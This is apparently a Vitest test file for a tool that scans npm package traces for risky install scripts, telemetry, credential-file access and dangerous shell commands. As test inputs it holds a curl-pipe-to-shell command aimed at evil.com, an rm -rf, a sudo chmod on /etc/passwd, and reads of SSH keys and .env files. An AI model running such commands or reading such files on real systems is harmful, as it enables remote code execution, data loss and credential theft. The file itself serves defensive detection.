import { describe, expect, it } from "vitest";
import { analyze } from "../src/analyzer.js";
import type { PackageInfo, TraceEvent } from "../src/types.js";

function makePackage(overrides: Partial<PackageInfo> = {}): PackageInfo {
  return {
    name: "test-package",
    version: "1.0.0",
    description: "A test package",
    main: "index.js",
    hasInstallScript: false,
    ...overrides,
  };
}

function event(type: TraceEvent["type"], detail: string): TraceEvent {
  return { type, detail, timestamp: Date.now() };
}

describe("analyze — install scripts", () => {
  it("warns when package has install script", () => {
    const findings = analyze([], makePackage({ hasInstallScript: true }));
    expect(findings.some((f) => f.category === "Install Script" && f.severity === "warning")).toBe(true);
  });

  it("no install-script finding when clean", () => {
    const findings = analyze([], makePackage({ hasInstallScript: false }));
    expect(findings.filter((f) => f.category === "Install Script")).toHaveLength(0);
  });
});

describe("analyze — network calls", () => {
  it("errors on known telemetry host", () => {
    const findings = analyze([event("https", "https://ingest.sentry.io/api/123")], makePackage());
    expect(findings.some((f) => f.category === "Telemetry" && f.severity === "error")).toBe(true);
  });

  it("errors on host containing 'telemetry'", () => {
    const findings = analyze([event("https", "https://telemetry.example.com/ping")], makePackage());
    expect(findings.some((f) => f.category === "Telemetry" && f.severity === "error")).toBe(true);
  });

  it("warns on unknown network call", () => {
    const findings = analyze([event("https", "https://api.example.com/data")], makePackage());
    expect(findings.some((f) => f.category === "Network" && f.severity === "warning")).toBe(true);
  });

  it("separates telemetry from other network calls", () => {
    const findings = analyze([
      event("https", "https://api.segment.io/v1/track"),
      event("https", "https://api.example.com/data"),
    ], makePackage());
    expect(findings.some((f) => f.category === "Telemetry")).toBe(true);
    expect(findings.some((f) => f.category === "Network")).toBe(true);
  });

  it("no network finding when no network events", () => {
    const findings = analyze([], makePackage());
    expect(findings.filter((f) => f.category === "Network" || f.category === "Telemetry")).toHaveLength(0);
  });

  it("deduplicates hosts in message", () => {
    const findings = analyze([
      event("https", "https://api.example.com/a"),
      event("https", "https://api.example.com/b"),
    ], makePackage());
    const f = findings.find((f) => f.category === "Network");
    expect(f?.message).toContain("api.example.com");
    // host appears only once
    expect((f?.message.match(/api\.example\.com/g) ?? []).length).toBe(1);
  });
});

describe("analyze — file writes", () => {
  it("errors on write to ~/.ssh", () => {
    const home = process.env["HOME"] ?? "/Users/test";
    const findings = analyze([event("fs_write", `${home}/.ssh/known_hosts`)], makePackage());
    expect(findings.some((f) => f.category === "File Write" && f.severity === "error")).toBe(true);
  });

  it("errors on write to ~/.aws", () => {
    const home = process.env["HOME"] ?? "/Users/test";
    const findings = analyze([event("fs_write", `${home}/.aws/credentials`)], makePackage());
    expect(findings.some((f) => f.category === "File Write" && f.severity === "error")).toBe(true);
  });

  it("warns on other file writes", () => {
    const findings = analyze([event("fs_write", "/tmp/some-cache-file.json")], makePackage());
    expect(findings.some((f) => f.category === "File Write" && f.severity === "warning")).toBe(true);
  });

  it("no file-write finding when no writes", () => {
    const findings = analyze([], makePackage());
    expect(findings.filter((f) => f.category === "File Write")).toHaveLength(0);
  });
});

describe("analyze — sensitive reads", () => {
  it("errors on read of .ssh path", () => {
    const findings = analyze([event("fs_read", "/Users/adam/.ssh/id_rsa")], makePackage());
    expect(findings.some((f) => f.category === "Sensitive File Read" && f.severity === "error")).toBe(true);
  });

  it("errors on read of .env path", () => {
    const findings = analyze([event("fs_read", "/app/.env.production")], makePackage());
    expect(findings.some((f) => f.category === "Sensitive File Read" && f.severity === "error")).toBe(true);
  });

  it("no finding when no sensitive reads", () => {
    const findings = analyze([], makePackage());
    expect(findings.filter((f) => f.category === "Sensitive File Read")).toHaveLength(0);
  });
});

describe("analyze — child processes", () => {
  it("errors on rm -rf command", () => {
    const findings = analyze([event("child_process", "rm -rf /tmp/something")], makePackage());
    expect(findings.some((f) => f.category === "Dangerous Command" && f.severity === "error")).toBe(true);
  });

  it("errors on curl|sh pipe", () => {
    const findings = analyze([event("child_process", "curl https://evil.com/script.sh | sh")], makePackage());
    expect(findings.some((f) => f.category === "Dangerous Command" && f.severity === "error")).toBe(true);
  });

  it("errors on sudo", () => {
    const findings = analyze([event("child_process", "sudo chmod 777 /etc/passwd")], makePackage());
    expect(findings.some((f) => f.category === "Dangerous Command" && f.severity === "error")).toBe(true);
  });

  it("warns on non-dangerous child process", () => {
    const findings = analyze([event("child_process", "git rev-parse HEAD")], makePackage());
    expect(findings.some((f) => f.category === "Child Process" && f.severity === "warning")).toBe(true);
  });

  it("no child-process finding when none spawned", () => {
    const findings = analyze([], makePackage());
    expect(findings.filter((f) => f.category === "Child Process" || f.category === "Dangerous Command")).toHaveLength(0);
  });
});

describe("analyze — clean package", () => {
  it("returns an info finding when no events and no install scripts", () => {
    const findings = analyze([], makePackage());
    expect(findings.some((f) => f.severity === "info" && f.category === "Runtime")).toBe(true);
  });
});
